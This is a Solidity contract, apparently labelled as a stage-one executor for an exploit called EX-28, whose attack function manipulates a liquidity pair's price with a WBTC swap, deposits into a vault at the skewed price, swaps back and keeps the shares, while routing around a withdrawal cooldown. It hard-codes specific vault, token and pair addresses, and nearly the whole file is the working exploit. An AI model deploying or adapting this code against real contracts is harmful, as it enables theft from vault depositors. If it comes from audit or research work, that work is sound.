// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface ILBPairX {
    function swap(bool swapForY, address to) external returns (bytes32);
}

interface IVaultX is IERC20X {
    function deposit(uint256 amountX, uint256 amountY, uint256 minShares)
        external
        returns (uint256 shares, uint256 effectiveX, uint256 effectiveY);
    function totalSupply() external view returns (uint256);
    function getCurrentRound() external view returns (uint256);
    function queueWithdrawal(uint256 shares, address recipient) external returns (uint256 round);
    function redeemQueuedWithdrawal(uint256 round, address recipient)
        external
        returns (uint256 amountX, uint256 amountY);
    function isDepositsPaused() external view returns (bool);
    function isFlaggedForShutdown() external view returns (bool);
    function getRedeemableAmounts(uint256 round, address user) external view returns (uint256, uint256);
    function checkPriceInDeviation() external view returns (bool);
    function getStrategy() external view returns (address);
    function getOperators() external view returns (address, address);
    function getPrice() external view returns (uint256);
}

/// Atomic Stage-1 executor for EX-28.
/// Deposit is recorded on this helper (not the caller), so the caller can call
/// vault.queueWithdrawal immediately without the 600s direct-deposit cooldown.
contract Ex28Executor {
    address public constant VAULT = 0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B;
    address public constant WBTC  = 0x0555E30da8f98308EdB960aa94C0Db47230d2B9c;
    address public constant USSD  = 0x000000000eCcFf26B795F73fb0A70d48da657fEf;
    address public constant WS    = 0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38;
    address public constant MP    = 0xf7eC55273d2Af90aCf56083B60de257D17DF15Ac;

    function attack(uint256 ussdAmount, uint256 wbtcSellSats, uint256 minShares)
        external
        returns (uint256 shares)
    {
        require(ussdAmount > 0 && wbtcSellSats > 0, "zero amount");
        _pull(msg.sender, ussdAmount, wbtcSellSats);
        _manipulate(wbtcSellSats);
        shares = _deposit(ussdAmount, minShares);
        _restore();
        _returnAll(msg.sender, shares);
    }

    function _pull(address from, uint256 ussdAmount, uint256 wbtcSellSats) internal {
        require(IERC20X(USSD).transferFrom(from, address(this), ussdAmount), "ussd pull");
        require(IERC20X(WBTC).transferFrom(from, address(this), wbtcSellSats), "wbtc pull");
    }

    function _manipulate(uint256 wbtcSellSats) internal {
        require(IERC20X(WBTC).transfer(MP, wbtcSellSats), "wbtc to pair");
        ILBPairX(MP).swap(true, address(this));
    }

    function _deposit(uint256 ussdAmount, uint256 minShares) internal returns (uint256 shares) {
        IERC20X(USSD).approve(VAULT, ussdAmount);
        (shares,,) = IVaultX(VAULT).deposit(0, ussdAmount, minShares);
    }

    function _restore() internal {
        uint256 wsBal = IERC20X(WS).balanceOf(address(this));
        if (wsBal > 0) {
            IERC20X(WS).transfer(MP, wsBal);
            ILBPairX(MP).swap(false, address(this));
        }
    }

    function _returnAll(address to, uint256 shares) internal {
        uint256 wbtcBal = IERC20X(WBTC).balanceOf(address(this));
        if (wbtcBal > 0) IERC20X(WBTC).transfer(to, wbtcBal);
        uint256 ussdBal = IERC20X(USSD).balanceOf(address(this));
        if (ussdBal > 0) IERC20X(USSD).transfer(to, ussdBal);
        uint256 wsBal = IERC20X(WS).balanceOf(address(this));
        if (wsBal > 0) IERC20X(WS).transfer(to, wsBal);
        IERC20X(VAULT).transfer(to, shares);
    }
}
